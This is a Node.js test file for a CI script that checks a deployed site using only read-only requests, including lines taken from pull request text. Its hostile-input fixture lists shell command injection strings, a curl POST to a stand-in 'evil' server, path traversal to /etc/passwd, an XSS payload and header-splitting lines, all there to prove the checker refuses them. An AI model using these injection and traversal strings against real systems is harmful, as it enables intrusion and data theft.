// Proves the live check is read-only and treats pull request text as untrusted.
// Run: node --test .github/scripts/live_check.test.mjs .github/scripts/live_check_report.test.mjs
//
// The check runs here against a stub site that records every request. Anything
// other than GET or HEAD, any request body, cookie or login header, and any
// request to a second "other host" server fails the test.

import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import http from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";

import { makeClient, parseLiveField, runLiveCheck, safePathProblem, MAX_AUTO, MAX_MANUAL } from "./live_check.mjs";

const SCRIPT = fileURLToPath(new URL("./live_check.mjs", import.meta.url));

const LOGIN_HTML = '<!DOCTYPE html><html><head><link rel="stylesheet" href="/_next/static/css/abc123.css"/></head><body>Sign in</body></html>';

/** A stand-in for the site. `overrides` maps "GET /path" to a handler. */
function startStub(overrides = {}) {
  const seen = [];
  const server = http.createServer((req, res) => {
    let bodyBytes = 0;
    req.on("data", (chunk) => { bodyBytes += chunk.length; });
    req.on("end", () => {
      seen.push({ method: req.method, url: req.url, headers: req.headers, bodyBytes });
      if (req.method !== "GET" && req.method !== "HEAD") { res.writeHead(500).end(); return; }
      const send = (status, type, body = "") => {
        res.writeHead(status, { "content-type": type });
        res.end(req.method === "HEAD" ? undefined : body);
      };
      const custom = overrides[`${req.method} ${req.url}`];
      if (custom) return custom(send, seen);
      switch (req.url) {
        case "/api/v1/health": return send(200, "application/json", '{"status":"healthy","database":"ok"}');
        case "/": return send(200, "text/html", "<html></html>");
        case "/login": return send(200, "text/html; charset=utf-8", LOGIN_HTML);
        case "/_next/static/css/abc123.css": return send(200, "text/css", "body{}");
        case "/dashboard": return send(200, "text/html", "<html>shell</html>");
        case "/api/v1/auth/me":
        case "/api/v1/opportunities/": return send(401, "application/json", '{"detail":"Not authenticated"}');
        case "/privacy": return send(200, "text/html", "<html>privacy</html>");
        default: return send(404, "text/plain", "not found");
      }
    });
  });
  return new Promise((resolve) => {
    server.listen(0, "127.0.0.1", () => {
      resolve({
        seen,
        base: `http://127.0.0.1:${server.address().port}`,
        port: server.address().port,
        close: () => new Promise((done) => server.close(done)),
      });
    });
  });
}

function assertReadOnly(seen) {
  assert.ok(seen.length > 0, "the stub saw no requests at all");
  for (const r of seen) {
    assert.ok(r.method === "GET" || r.method === "HEAD", `write request sent: ${r.method} ${r.url}`);
    assert.equal(r.bodyBytes, 0, `request body sent with ${r.method} ${r.url}`);
    for (const h of ["authorization", "cookie", "x-api-key", "content-length", "content-type"]) {
      assert.equal(r.headers[h], undefined, `header ${h} sent with ${r.method} ${r.url}`);
    }
    assert.ok(!r.url.includes("?"), `query string sent: ${r.url}`);
  }
}

function runCli(args, env) {
  return new Promise((resolve) => {
    // execFile, not exec: no shell is involved, as in the workflow.
    execFile(process.execPath, [SCRIPT, ...args], { env: { PATH: process.env.PATH, ...env } },
      (error, stdout, stderr) => resolve({ code: error ? error.code : 0, stdout, stderr }));
  });
}

const CORE = [
  "GET /api/v1/health", "HEAD /", "GET /login", "GET /_next/static/css/abc123.css",
  "GET /dashboard", "GET /api/v1/auth/me", "GET /api/v1/opportunities/",
];

function hostileBody(evilPort, marker) {
  return [
    "Closes #1",
    "",
    "## How to check it is live",
    "<!-- GET /hidden-in-a-comment -> 200 -->",
    "- GET /privacy -> 200",
    "- `GET /privacy -> 200`",
    "- POST /api/v1/auth/login -> 200",
    "- DELETE /api/v1/projects/1 -> 204",
    "- PUT /api/v1/settings -> 200",
    "- get /privacy -> 200",
    `- GET http://127.0.0.1:${evilPort}/steal -> 200`,
    `- GET //127.0.0.1:${evilPort}/steal -> 200`,
    `- GET /\\127.0.0.1:${evilPort}/steal -> 200`,
    `- GET /@127.0.0.1:${evilPort}/steal -> 200`,
    "- GET /api/v1/deals?token=secret -> 200",
    "- GET /../../etc/passwd -> 200",
    "- GET /a/%2e%2e/b -> 200",
    "- GET /api/v1/integrations/google/callback -> 200",
    "- GET /api/v1/auth/google -> 200",
    "- GET /review/abc123 -> 200",
    `- GET /$(touch ${marker}) -> 200`,
    `- GET /x;touch\${IFS}${marker} -> 200`,
    `- GET /\`touch ${marker}\` -> 200`,
    `- GET /privacy -> 200; touch ${marker}`,
    `- GET /privacy -> 200 && curl -X POST http://127.0.0.1:${evilPort}/`,
    "- GET /privacy -> 200\r\nPOST /api/v1/auth/login -> 200",
    "- GET /privacy\u2028POST /api/v1/x -> 200",
    "- GET /privacy -> 999",
    "- GET /privacy -> 500",
    "- Open the pipeline page and ping @robin <img src=x onerror=alert(1)> [link](https://evil.example)",
    "- none",
    "",
    "## Risk",
    "- GET /after-the-section -> 200",
  ].join("\n");
}

test("the real command sends only GET and HEAD, even with hostile pull request text", async () => {
  const site = await startStub();
  const evil = await startStub();
  const dir = mkdtempSync(join(tmpdir(), "live-check-"));
  const marker = join(dir, "pwned");
  try {
    const targets = join(dir, "targets.json");
    const out = join(dir, "result.json");
    writeFileSync(targets, JSON.stringify({ prs: [{ number: 7, body: hostileBody(evil.port, marker) }] }));
    const run = await runCli(["--targets", targets, "--out", out],
      { LIVE_CHECK_BASE_URL: site.base, LIVE_CHECK_RETRY_MS: "5" });
    assert.equal(run.code, 0, run.stdout + run.stderr);

    assertReadOnly(site.seen);
    assert.deepEqual(site.seen.map((r) => `${r.method} ${r.url}`), [...CORE, "GET /privacy"]);
    assert.equal(evil.seen.length, 0, "a request left the site's own host");
    assert.equal(existsSync(marker), false, "text from the pull request was executed");

    const result = JSON.parse(readFileSync(out, "utf8"));
    assert.equal(result.ok, true);
    const pr = result.prs["7"];
    assert.deepEqual(pr.auto.map((a) => a.request), ["GET /privacy"]);
    assert.ok(pr.manual.length >= 10, "the unsafe lines were dropped instead of left for a person");
    for (const m of pr.manual) {
      assert.ok(!/[`\n\r\u2028]/.test(m.text), `unsafe characters kept in checklist text: ${JSON.stringify(m.text)}`);
    }
    assert.ok(pr.manual.some((m) => m.text.startsWith("POST /api/v1/auth/login") && /not run/.test(m.reason)));
    assert.ok(!JSON.stringify(result).includes("hidden-in-a-comment"));
    assert.ok(!JSON.stringify(result).includes("after-the-section"));
  } finally {
    await site.close();
    await evil.close();
  }
});

test("the client refuses any method but GET and HEAD, and any unsafe path", async () => {
  const site = await startStub();
  try {
    const client = makeClient(site.base);
    for (const method of ["POST", "PUT", "PATCH", "DELETE", "OPTIONS", "get", "Post"]) {
      await assert.rejects(client.request(method, "/login"), /only send GET or HEAD/);
    }
    for (const path of ["/a?b=1", "//evil.example/x", "/a/../b", "/a b", "/a#b", "/a%2fb", "http://evil.example/", "", "/x\ny", "/api/v1/integrations/x", "/a\\b", "/@evil"]) {
      await assert.rejects(client.request("GET", path), /refusing/, path);
    }
    assert.equal(site.seen.length, 0);
    assert.throws(() => makeClient("http://example.com"), /https/);
    assert.throws(() => makeClient("https://user:pw@example.com"), /bare origin/);
    assert.throws(() => makeClient("https://example.com/path"), /bare origin/);
  } finally {
    await site.close();
  }
});

test("redirects are not followed", async () => {
  const evil = await startStub();
  const site = await startStub({
    "GET /dashboard": (send) => send(307, "text/html"),
  });
  // A redirect with a Location to another host must be reported, not followed.
  const redirecting = await startStub({
    "GET /privacy": (send) => send(200, "text/html", "ok"),
  });
  try {
    const hop = http.createServer((req, res) => {
      res.writeHead(302, { location: `${evil.base}/landed` }).end();
    });
    await new Promise((r) => hop.listen(0, "127.0.0.1", r));
    const client = makeClient(`http://127.0.0.1:${hop.address().port}`);
    const res = await client.request("GET", "/dashboard");
    assert.equal(res.status, 302);
    assert.equal(evil.seen.length, 0, "the redirect was followed to another host");
    await new Promise((r) => hop.close(r));
  } finally {
    await site.close();
    await evil.close();
    await redirecting.close();
  }
});

test("a failing site fails the check and says what failed", async () => {
  const site = await startStub({
    "GET /api/v1/health": (send) => send(503, "application/json", '{"status":"unhealthy","database":"unreachable"}'),
  });
  const dir = mkdtempSync(join(tmpdir(), "live-check-"));
  try {
    const out = join(dir, "result.json");
    const run = await runCli(["--out", out], { LIVE_CHECK_BASE_URL: site.base, LIVE_CHECK_RETRY_MS: "5", LIVE_CHECK_ATTEMPTS: "3" });
    assert.equal(run.code, 1);
    assert.match(run.stdout, /RESULT: FAILED/);
    const result = JSON.parse(readFileSync(out, "utf8"));
    assert.equal(result.ok, false);
    assert.equal(result.core[0].ok, false);
    assert.equal(result.core[0].tries, 3);
    assert.match(result.core[0].detail, /expected 200, got 503/);
    assertReadOnly(site.seen);
  } finally {
    await site.close();
  }
});

test("a brief failure right after a deploy is retried and passes", async () => {
  let calls = 0;
  const site = await startStub({
    "GET /api/v1/health": (send) => {
      calls += 1;
      return calls < 3 ? send(502, "text/html", "bad gateway") : send(200, "application/json", '{"status":"healthy","database":"ok"}');
    },
  });
  try {
    const result = await runLiveCheck({ base: site.base, retryMs: 5 });
    assert.equal(result.ok, true);
    assert.equal(result.core[0].tries, 3);
    assertReadOnly(site.seen);
  } finally {
    await site.close();
  }
});

test("each fixed check can fail", async () => {
  const cases = {
    "HEAD /": (send) => send(500, "text/html"),
    "GET /login": (send) => send(200, "application/json", "{}"),
    "GET /_next/static/css/abc123.css": (send) => send(404, "text/plain"),
    "GET /dashboard": (send) => send(500, "text/html", "<html>error</html>"),
    "GET /api/v1/auth/me": (send) => send(200, "application/json", "{}"),
    "GET /api/v1/opportunities/": (send) => send(200, "application/json", "[]"),
  };
  for (const [route, handler] of Object.entries(cases)) {
    const site = await startStub({ [route]: handler });
    try {
      const result = await runLiveCheck({ base: site.base, retryMs: 1, attempts: 2 });
      assert.equal(result.ok, false, `${route} broken should fail the check`);
      assertReadOnly(site.seen);
    } finally {
      await site.close();
    }
  }
});

test("a failed line from one pull request fails only that pull request", async () => {
  const site = await startStub();
  try {
    const result = await runLiveCheck({
      base: site.base, retryMs: 1, attempts: 2,
      prs: [
        { number: 1, body: "## How to check it is live\nGET /dashboard/missing -> 200" },
        { number: 2, body: "## How to check it is live\nGET /privacy -> 200\nGET /dashboard/missing -> 404" },
        { number: 3, body: "no section here" },
      ],
    });
    assert.equal(result.coreOk, true);
    assert.equal(result.ok, false);
    assert.equal(result.prs["1"].ok, false);
    assert.equal(result.prs["2"].ok, true);
    assert.equal(result.prs["3"].ok, true);
    assert.equal(result.prs["3"].fieldFound, false);
    assertReadOnly(site.seen);
  } finally {
    await site.close();
  }
});

test("the section parser is strict", () => {
  const many = Array.from({ length: 30 }, (_, i) => `- GET /dashboard/p${i} -> 200`).join("\n");
  const parsed = parseLiveField(`## How to check it is live\n${many}\n${"- look at a page\n".repeat(40)}`);
  assert.equal(parsed.auto.length, MAX_AUTO);
  assert.equal(parsed.manual.length, MAX_MANUAL);
  assert.equal(parsed.truncated, true);

  assert.deepEqual(parseLiveField("## How to check it\nGET /privacy -> 200"), { found: false, auto: [], manual: [] });
  assert.deepEqual(parseLiveField(null), { found: false, auto: [], manual: [] });
  assert.deepEqual(parseLiveField("## How to check it is live\nnone\n").auto, []);
  assert.deepEqual(parseLiveField("## How to check it is live\nnone\n").manual, []);
  assert.deepEqual(parseLiveField("## How to check it is live\r\n1. GET /login -> 200\r\n- [ ] GET /api/v1/auth/me -> 401\r\n").auto,
    [{ path: "/login", status: 200 }, { path: "/api/v1/auth/me", status: 401 }]);
  // Extra words on the line mean it is not run.
  assert.equal(parseLiveField("## How to check it is live\nGET /login -> 200 please").auto.length, 0);
  assert.equal(parseLiveField("## How to check it is live\nrun GET /login -> 200").auto.length, 0);
  assert.equal(parseLiveField("## How to check it is live\nHEAD /login -> 200").auto.length, 0);

  assert.equal(safePathProblem("/login"), null);
  assert.equal(safePathProblem("/api/v1/health"), null);
  for (const bad of ["login", "/a?b", "/a//b", "/./a", "/a/..", "/A/Callback", "/api/v1/integrations/slotbook/webhook", "/x".repeat(150), "/\u00E9"]) {
    assert.notEqual(safePathProblem(bad), null, bad);
  }
});

test("out of time: remaining checks are marked not tried, and the result is still returned", async () => {
  const site = await startStub();
  try {
    const result = await runLiveCheck({ base: site.base, retryMs: 1, budgetMs: -1, prBudgetMs: -1,
      prs: [{ number: 1, body: "## How to check it is live\nGET /privacy -> 200" }] });
    assert.equal(result.ok, false);
    assert.equal(site.seen.length, 0);
    assert.ok(result.core.every((c) => !c.ok));
    assert.match(result.core[0].detail, /ran out of time/);
    assert.equal(result.prs["1"].ok, false);
  } finally {
    await site.close();
  }
});

test("only listed addresses may be requested: a new kind of path is refused until it is added on purpose", () => {
  const allowed = [
    "/", "/login", "/privacy", "/eula", "/dashboard", "/dashboard/pipeline", "/dashboard/projects/12",
    "/_next/static/css/a.css", "/api/v1/health", "/api/v1/auth/me", "/api/v1/opportunities/",
    "/api/v1/reports/deal-velocity", "/api/v1/projects/12/tasks", "/api/v1/client-review/summary",
  ];
  for (const path of allowed) assert.equal(safePathProblem(path), null, path);
  const refused = [
    // client review links opened by a secret token, and the pages behind them
    "/review/abc123", "/api/v1/public/reviews/abc123", "/api/v1/public",
    // sign-in, integrations, webhooks, scheduled jobs, admin
    "/api/v1/auth/google", "/api/v1/auth/login", "/api/v1/auth", "/auth/callback",
    "/api/v1/integrations/google/auth-url", "/api/v1/integrations/slotbook/webhook",
    "/api/v1/cron/status", "/api/v1/admin/sync/log",
    // not on the list at all
    "/health", "/docs", "/openapi.json", "/api/v2/health", "/api/v1", "/api/v1/unknown-thing", "/.env", "/robots.txt",
    // a listed name used as the start of another
    "/dashboardx", "/loginx", "/api/v1/authx/me", "/api/v1/auth/me/x", "/api/v1/healthz", "/api/v1/projectsx",
    // a listed prefix with a blocked word further down
    "/api/v1/projects/1/webhook", "/dashboard/settings/integrations", "/api/v1/users/token",
  ];
  for (const path of refused) assert.notEqual(safePathProblem(path), null, path);
  const parsed = parseLiveField(`## How to check it is live\n${refused.map((p) => `GET ${p} -> 200`).join("\n")}`);
  assert.equal(parsed.auto.length, 0);
});

test("each pull request has its own time: slow, wrong lines in one do not fail another", async () => {
  const slow = (send) => setTimeout(() => send(500, "text/plain", "slow"), 60);
  const site = await startStub({ "GET /dashboard/slow1": slow, "GET /dashboard/slow2": slow, "GET /dashboard/slow3": slow });
  try {
    const result = await runLiveCheck({
      base: site.base, retryMs: 1, attempts: 2, prBudgetMs: 100,
      prs: [
        { number: 1, body: "## How to check it is live\nGET /dashboard/slow1 -> 200\nGET /dashboard/slow2 -> 200\nGET /dashboard/slow3 -> 200" },
        { number: 2, body: "## How to check it is live\nGET /privacy -> 200" },
      ],
    });
    assert.equal(result.prs["1"].ok, false);
    assert.match(result.prs["1"].auto[2].detail, /ran out of time/, "pull request 1 should have used up its own time");
    assert.equal(result.prs["2"].ok, true, "pull request 2 was failed by pull request 1's lines");
    assert.equal(result.prs["2"].auto[0].tries, 1);
    assertReadOnly(site.seen);
  } finally {
    await site.close();
  }
});
